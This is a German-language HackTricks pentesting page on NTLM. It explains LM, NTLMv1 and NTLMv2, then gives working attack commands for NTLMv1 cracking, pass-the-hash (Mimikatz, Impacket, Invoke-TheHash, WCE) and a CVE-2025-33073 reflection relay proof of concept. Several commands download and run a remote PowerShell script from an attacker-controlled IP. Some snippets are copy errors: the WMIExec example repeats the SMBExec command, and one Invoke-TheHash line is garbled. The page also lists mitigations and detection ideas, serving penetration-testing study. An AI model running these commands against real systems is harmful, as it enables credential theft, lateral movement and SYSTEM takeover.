# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

In Umgebungen, in denen **Windows XP und Server 2003** eingesetzt werden, kommen LM-Hashes (Lan Manager) zum Einsatz, obwohl allgemein bekannt ist, dass sie leicht kompromittiert werden können. Ein bestimmter LM-Hash, `AAD3B435B51404EEAAD3B435B51404EE`, weist darauf hin, dass LM nicht verwendet wird; er entspricht dem Hash einer leeren Zeichenfolge.

Das Authentifizierungsprotokoll **Kerberos** ist standardmäßig die primär verwendete Methode. NTLM (NT LAN Manager) kommt unter bestimmten Umständen zum Einsatz: wenn Active Directory fehlt, die Domäne nicht existiert, Kerberos aufgrund einer fehlerhaften Konfiguration nicht funktioniert oder Verbindungen über eine IP-Adresse statt über einen gültigen Hostnamen hergestellt werden.

Der Header **„NTLMSSP“** in Netzwerkpaketen weist auf einen NTLM-Authentifizierungsvorgang hin.

Die Unterstützung der Authentifizierungsprotokolle LM, NTLMv1 und NTLMv2 erfolgt durch eine bestimmte DLL unter `%windir%\Windows\System32\msv1\_0.dll`.

**Wichtige Punkte**:

- LM-Hashes sind anfällig, und ein leerer LM-Hash (`AAD3B435B51404EEAAD3B435B51404EE`) bedeutet, dass LM nicht verwendet wird.
- Kerberos ist die standardmäßige Authentifizierungsmethode; NTLM wird nur unter bestimmten Bedingungen verwendet.
- NTLM-Authentifizierungspakete sind am Header „NTLMSSP“ zu erkennen.
- Die Protokolle LM, NTLMv1 und NTLMv2 werden von der Systemdatei `msv1\_0.dll` unterstützt.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 und NTLMv2

Sie können überprüfen und konfigurieren, welches Protokoll verwendet wird:

### GUI

Führen Sie _secpol.msc_ aus -> Lokale Richtlinien -> Sicherheitsoptionen -> Netzwerksicherheit: LAN Manager-Authentifizierungsebene. Es gibt 6 Ebenen (von 0 bis 5).

![LM, NTLMv1 und NTLMv2 – GUI: Führen Sie secpol.msc aus – Lokale Richtlinien – Sicherheitsoptionen – Netzwerksicherheit: LAN Manager-Authentifizierungsebene. Es gibt 6 Ebenen (von 0 bis 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Registrierung

Dadurch wird Ebene 5 festgelegt:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Mögliche Werte:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Grundlegendes NTLM-Domänenauthentifizierungsschema

1. Der **Benutzer** gibt seine **Anmeldedaten** ein.
2. Der Clientcomputer **sendet eine Authentifizierungsanforderung** und übermittelt dabei den **Domänennamen** und den **Benutzernamen**.
3. Der **Server** sendet die **Challenge**
4. Der **Client verschlüsselt** die **Challenge** mit dem Hash des Passworts als Schlüssel und sendet sie als Antwort
5. Der **Server sendet** dem **Domänencontroller** den **Domänennamen, den Benutzernamen, die Challenge und die Antwort**. Wenn **kein** Active Directory konfiguriert ist oder der Domänenname dem Namen des Servers entspricht, werden die Anmeldedaten **lokal überprüft**.
6. Der **Domänencontroller überprüft, ob alles korrekt ist** , und sendet die Informationen an den Server

Der **Server** und der **Domänencontroller** können über den **sicheren Kanal** mithilfe des **Netlogon** -Servers eine Verbindung herstellen, da der Domänencontroller das Passwort des Servers kennt (es befindet sich in der **NTDS.DIT** -Datenbank).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Lokales NTLM-Authentifizierungsschema

Die Authentifizierung funktioniert wie bereits **zuvor erwähnt, aber** der **Server** kennt den **Hash des Benutzers** , der sich authentifizieren möchte, in der **SAM** -Datei. Anstatt also den Domänencontroller zu fragen, **überprüft der Server selbst** , ob sich der Benutzer authentifizieren kann.

### NTLMv1-Challenge

Die **Challenge ist 8 Byte lang** , und die **Antwort ist 24 Byte** lang.

Der **NT-Hash (16 Byte)** wird in **3 Teile zu je 7 Byte** aufgeteilt (7B + 7B + (2B+0x00\*5)): Der **letzte Teil wird mit Nullen aufgefüllt**. Dann wird die **Challenge** mit jedem Teil **separat verschlüsselt** , und die **resultierenden** verschlüsselten Bytes werden **aneinandergehängt**. Insgesamt: 8B + 8B + 8B = 24 Byte.

**Probleme**:

- Mangelnde **Zufälligkeit**
- Die 3 Teile können **einzeln angegriffen werden** , um den NT-Hash zu ermitteln
- **DES lässt sich knacken**
- Der 3. Schlüssel besteht immer aus **5 Nullen**.
- Bei derselben **Challenge** ist die **Antwort** immer **gleich**. Man kann dem Opfer also als **Challenge** die Zeichenfolge „**1122334455667788**“ vorgeben und die verwendete Antwort mithilfe von **vorberechneten Rainbow Tables** angreifen.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>NTLMv1-Angriff

Uneingeschränkte Delegierung ist in modernen Umgebungen weniger verbreitet, doch ein erreichbarer **Druckwarteschlangendienst** kann weiterhin missbraucht werden, um einen Host dazu zu zwingen, sich bei einem solchen Host zu authentifizieren.

Man könnte einige Anmeldedaten/Sitzungen, auf die man bereits in AD Zugriff hat, missbrauchen, um **den Drucker zur Authentifizierung aufzufordern** – bei einem **Host unter eigener Kontrolle**. Dann kann man mit `metasploit auxiliary/server/capture/smb` oder `responder` die **Authentifizierungs-Challenge auf 1122334455667788 festlegen**, den Authentifizierungsversuch abfangen und ihn, falls er mit **NTLMv1** durchgeführt wurde, **knacken**.\
Wenn Sie `responder` verwenden, können Sie versuchen, **das Flag `--lm` zu verwenden** , um die **Authentifizierung** **herabzustufen** .\
_Beachten Sie, dass für diese Technik die Authentifizierung mit NTLMv1 erfolgen muss (NTLMv2 ist nicht geeignet)._

Denken Sie daran, dass der Drucker während der Authentifizierung das Computerkonto verwendet und Computerkonten **lange, zufällige Passwörter** haben, die Sie mit gängigen **Wörterbüchern** **wahrscheinlich nicht knacken können** . Die **NTLMv1** -Authentifizierung **verwendet DES** ([weitere Informationen hier](#ntlmv1-challenge)), sodass Sie das Passwort mithilfe spezieller DES-Cracking-Dienste knacken können (zum Beispiel mit [https://crack.sh/](https://crack.sh) oder [https://ntlmv1.com/](https://ntlmv1.com)).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>NTLMv1-Angriff mit Hashcat

NTLMv1 lässt sich auch mit dem [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi) angreifen, das abgefangene NTLMv1-Nachrichten in Formate umwandelt, die für Hashcat geeignet sind.<sup>[[1]](#references)</sup>

Der Befehl

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

würde Folgendes ausgeben:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Erstellen Sie eine Datei mit folgendem Inhalt:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Führen Sie Hashcat aus (am besten verteilt mit einem Tool wie Hashtopolis), da es andernfalls mehrere Tage dauern wird.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

In diesem Fall kennen wir das Passwort dafür: „password“. Für die Demo schummeln wir also:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Nun müssen wir die hashcat-utilities verwenden, um die geknackten DES-Schlüssel in Teile des NTLM-Hashes umzuwandeln:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Und schließlich der letzte Teil:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Fügen Sie sie zusammen:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### NTLMv2-Challenge

Die **Challenge ist 8 Byte lang** , und es werden **2 Antworten gesendet**: Eine ist **24 Byte** lang, und die Länge der **anderen** ist **variabel**.

**Die erste Antwort** wird durch Verschlüsselung der aus **Client und Domäne** bestehenden **Zeichenfolge** mit **HMAC_MD5** erzeugt; dabei wird als **Schlüssel** der **MD4-Hash** des **NT-Hashes** verwendet. Anschließend wird das **Ergebnis** als **Schlüssel** verwendet, um die **Challenge** mit **HMAC_MD5** zu verschlüsseln. Dazu wird **eine 8 Byte lange Client-Challenge hinzugefügt**. Insgesamt: 24 B.

Die **zweite Antwort** wird aus **mehreren Werten** gebildet (einer neuen Client-Challenge, einem **Zeitstempel** , um **Replay-Angriffe** zu verhindern …).

Wenn Sie eine **PCAP-Datei mit einem erfolgreichen Authentifizierungsaustausch** haben, extrahieren Sie die Domäne, den Benutzernamen, die Server-Challenge und die NTLMv2-Antwort, formatieren Sie den Mitschnitt für Hashcat und verwenden Sie den Modus `5600`, um zu versuchen, das Passwort wiederherzustellen. Die archivierte praktische Anleitung enthält weiterhin das Verfahren zum Extrahieren der Paketfelder, während die Beispiele von Hashcat das aktuell akzeptierte Format festlegen.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Hash-Weitergabe

**Sobald du den Hash des Opfers hast**, kannst du ihn verwenden, um dich als das Opfer **auszugeben** .\
Du musst ein **Tool** verwenden, das die **NTLM-Authentifizierung mit** diesem **Hash** **durchführt** , **oder** du kannst eine neue **sessionlogon** erstellen und diesen **Hash** in die **LSASS** **injizieren** , sodass bei jeder **NTLM-Authentifizierung** dieser **Hash verwendet wird.** Letzteres macht mimikatz.

**Bitte beachte, dass du Pass-the-Hash-Angriffe auch mit Computerkonten durchführen kannst.**

### **Mimikatz**

**Muss als Administrator ausgeführt werden**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Dadurch wird ein Prozess unter dem aktuellen lokalen Benutzer gestartet, während LSASS die angegebenen Anmeldedaten der ausgehenden Netzwerkanmeldung zuordnet. Anschließend kannst du als angegebener Benutzer auf Netzwerkressourcen zugreifen – ähnlich wie mit `runas /netonly` –, ohne das Klartextpasswort zu kennen.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash unter Linux

Mit Pass-the-Hash von Linux aus kannst du Code auf Windows-Computern ausführen.\
[**Sieh dir praktische Beispiele zur Ausführung von Pass-the-Hash mit Impacket PsExec an.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Kompilierte Impacket-Tools für Windows

Du kannst [hier Impacket-Binärdateien für Windows herunterladen](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (In diesem Fall musst du einen Befehl angeben. cmd.exe und powershell.exe eignen sich nicht, um eine interaktive Shell zu erhalten.)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Es gibt noch einige weitere Impacket-Binärdateien …

### Invoke-TheHash

Die PowerShell-Skripte erhältst du hier: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Diese Funktion kombiniert die zuvor genannten Modi. Du kannst **mehrere Hosts** angeben, bestimmte Ziele ausschließen und zwischen _SMBExec, WMIExec, SMBClient_ oder _SMBEnum_ wählen. Wenn Sie **SMBExec** oder **WMIExec** ohne einen _**Command**_ -Parameter auswählen, wird lediglich geprüft, ob Sie über ausreichende Berechtigungen verfügen.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM: Pass-the-Hash-Angriff](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows-Anmeldeinformationseditor (WCE)

**Muss als Administrator ausgeführt werden**

Dieses Tool macht dasselbe wie Mimikatz (ändert den LSASS-Speicher).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Manuelle Windows-Remoteausführung mit Benutzername und Passwort


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Anmeldedaten von einem Windows-Host extrahieren

Weitere Informationen finden Sie unter [**Windows-Anmeldedaten stehlen**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Internal-Monologue-Angriff

Der Internal-Monologue-Angriff ist eine unauffällige Technik zum Extrahieren von Anmeldedaten, mit der ein Angreifer NTLM-Hashes vom Computer eines Opfers abrufen kann, **ohne direkt mit dem LSASS-Prozess zu interagieren**. Im Gegensatz zu Mimikatz, das Hashes direkt aus dem Speicher ausliest und häufig von Endpunktsicherheitslösungen oder Credential Guard blockiert wird, nutzt dieser Angriff **lokale Aufrufe des NTLM-Authentifizierungspakets (MSV1_0) über die Security Support Provider Interface (SSPI)**. Der Angreifer **stuft zunächst die NTLM-Einstellungen herab** (z. B. LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic), um sicherzustellen, dass NetNTLMv1 zulässig ist. Anschließend imitiert er vorhandene Benutzertoken, die von laufenden Prozessen bezogen wurden, und löst lokal eine NTLM-Authentifizierung aus, um mithilfe einer bekannten Challenge NetNTLMv1-Antworten zu erzeugen.<sup>[[4]](#references)</sup>

Nachdem der Angreifer diese NetNTLMv1-Antworten abgefangen hat, kann er die ursprünglichen NTLM-Hashes mithilfe von **vorberechneten Rainbow Tables** schnell wiederherstellen und so weitere Pass-the-Hash-Angriffe zur lateralen Bewegung ermöglichen. Entscheidend ist, dass der Internal-Monologue-Angriff unauffällig bleibt, da er keinen Netzwerkverkehr erzeugt, keinen Code einschleust und keine direkten Speicherauszüge auslöst. Dadurch ist er für Verteidiger schwerer zu erkennen als herkömmliche Methoden wie Mimikatz.

Wird NetNTLMv1 aufgrund durchgesetzter Sicherheitsrichtlinien nicht akzeptiert, kann der Angreifer möglicherweise keine NetNTLMv1-Antwort abrufen.

Um diesen Fall abzudecken, wurde das Internal-Monologue-Tool aktualisiert: Es bezieht dynamisch ein Servertoken über `AcceptSecurityContext()`, um auch dann **NetNTLMv2-Antworten abzufangen** , wenn NetNTLMv1 fehlschlägt. NetNTLMv2 ist zwar viel schwieriger zu knacken, eröffnet aber in begrenzten Fällen weiterhin Möglichkeiten für Relay-Angriffe oder Offline-Brute-Force-Angriffe.

Der PoC ist unter **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)** zu finden.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>NTLM-Relay und Responder

**Eine ausführlichere Anleitung zur Durchführung dieser Angriffe finden Sie hier:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>NTLM-Challenges aus einem Netzwerk-Mitschnitt auslesen

**Sie können** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide) verwenden

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>NTLM- und Kerberos-*Reflection* über serialisierte SPNs (CVE-2025-33073)

Windows umfasst mehrere Schutzmaßnahmen, die *Reflection* -Angriffe verhindern sollen. Dabei wird eine von einem Host ausgehende NTLM- (oder Kerberos-)Authentifizierung an denselben **selben** Host zurückgeleitet, um SYSTEM-Berechtigungen zu erlangen.  

Microsoft durchbrach die meisten öffentlich bekannten Angriffsketten mit MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) und späteren Patches, allerdings zeigt **CVE-2025-33073** , dass sich die Schutzmaßnahmen weiterhin umgehen lassen, indem ausgenutzt wird, wie der **SMB-Client Dienstprinzipalnamen (SPNs) abschneidet** , die *marshalled* (serialisierte) Zielinformationen enthalten.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Kurzfassung des Fehlers
1. Ein Angreifer registriert einen **DNS-A-Eintrag** , dessen Bezeichnung einen marshalled SPN codiert – z. B.
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Das Opfer wird dazu gebracht, sich bei diesem Hostnamen zu authentifizieren (PetitPotam, DFSCoerce usw.).
3. Wenn der SMB-Client die Zielzeichenfolge `cifs/srv11UWhRCAAAAA…` an `lsasrv!LsapCheckMarshalledTargetInfo` übergibt, **entfernt** der Aufruf von `CredUnmarshalTargetInfo` das serialisierte Blob, sodass **`cifs/srv1`** übrig bleibt.
4. `msv1_0!SspIsTargetLocalhost` (oder das Kerberos-Äquivalent) stuft das Ziel nun als *localhost* ein, weil der kurze Hostnamensteil mit dem Computernamen (`SRV1`) übereinstimmt.
5. Folglich setzt der Server `NTLMSSP_NEGOTIATE_LOCAL_CALL` und fügt das **SYSTEM-Zugriffstoken von LSASS** in den Kontext ein (bei Kerberos wird ein mit SYSTEM markierter Sitzungsschlüssel erstellt).
6. Durch das Weiterleiten dieser Authentifizierung mit `ntlmrelayx.py` **oder** `krbrelayx.py` erhält man vollständige SYSTEM-Rechte auf demselben Host.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>Kurzer PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Patch und Gegenmaßnahmen
* Der KB-Patch für **CVE-2025-33073** fügt eine Prüfung in `mrxsmb.sys::SmbCeCreateSrvCall` hinzu, die jede SMB-Verbindung blockiert, deren Ziel marshalled Informationen enthält (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Erzwingen Sie **SMB-Signierung** für SMB-Relay-Ziele. Bei anderen Zielen sollten die jeweiligen Anforderungen des Protokolls an Signierung oder Extended Protection sowie der Patchstand geprüft werden; SMB-Signierung allein entscheidet nicht darüber, ob ein HTTPS-WinRM-Relay möglich ist.
* Überwachen Sie DNS-Einträge, die `*<base64>...*` ähneln, und blockieren Sie Zwangsauthentifizierungsvektoren (PetitPotam, DFSCoerce, AuthIP usw.).

### <span class="translation-source-anchor" id="detection-ideas"></span>Erkennungsmöglichkeiten
* Netzwerkaufzeichnungen mit `NTLMSSP_NEGOTIATE_LOCAL_CALL`, bei denen Client-IP ≠ Server-IP gilt.
* Kerberos-AP-REQ mit einem Sitzungsschlüssel und einem Client-Prinzipal, der dem Hostnamen entspricht.
* Windows-Ereignisse 4624/4648 mit SYSTEM-Anmeldungen, unmittelbar gefolgt von entfernten SMB-Schreibvorgängen desselben Hosts.<sup>[[5]](#references)</sup>

Ein serialisierter DNS-Name mit Zielinformationen kann die erzwungene Authentifizierung auch zu einem Angreifer lenken, um ein **protokollübergreifendes Relay** an einen AD-CS-Webregistrierungsendpunkt durchzuführen. Dies ist ein separates Ergebnis gegenüber einer Reflexion auf demselben Host: Die [ESC8-Registrierungsbedingungen](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), DNS-Schreibrechte, ein Zwangsauthentifizierungspfad und der Patchstand des Ziels müssen unabhängig voneinander bewertet werden.

Die Variante der lokalen Reflexion vom **März 2026** , die **beliebige SMB-Ports** und **Wiederverwendung von TCP-Verbindungen** ausnutzt, um `NT AUTHORITY\SYSTEM` zu erreichen, wird hier beschrieben:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen
- [1] [evilmog/ntlmv1-multi – NTLMv1-Multitool](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashcat-Beispiel-Hashes – NetNTLMv2 (Modus 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – PowerShell-Tools für Pass-the-Hash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Interner Monolog-Angriff: NTLM-Hashes abrufen, ohne LSASS anzufassen](https://github.com/eladshamir/Internal-Monologue)
- [5] [NTLM-Reflection ist tot, lang lebe NTLM-Reflection!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Einen NTLMv2-Hash knacken – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
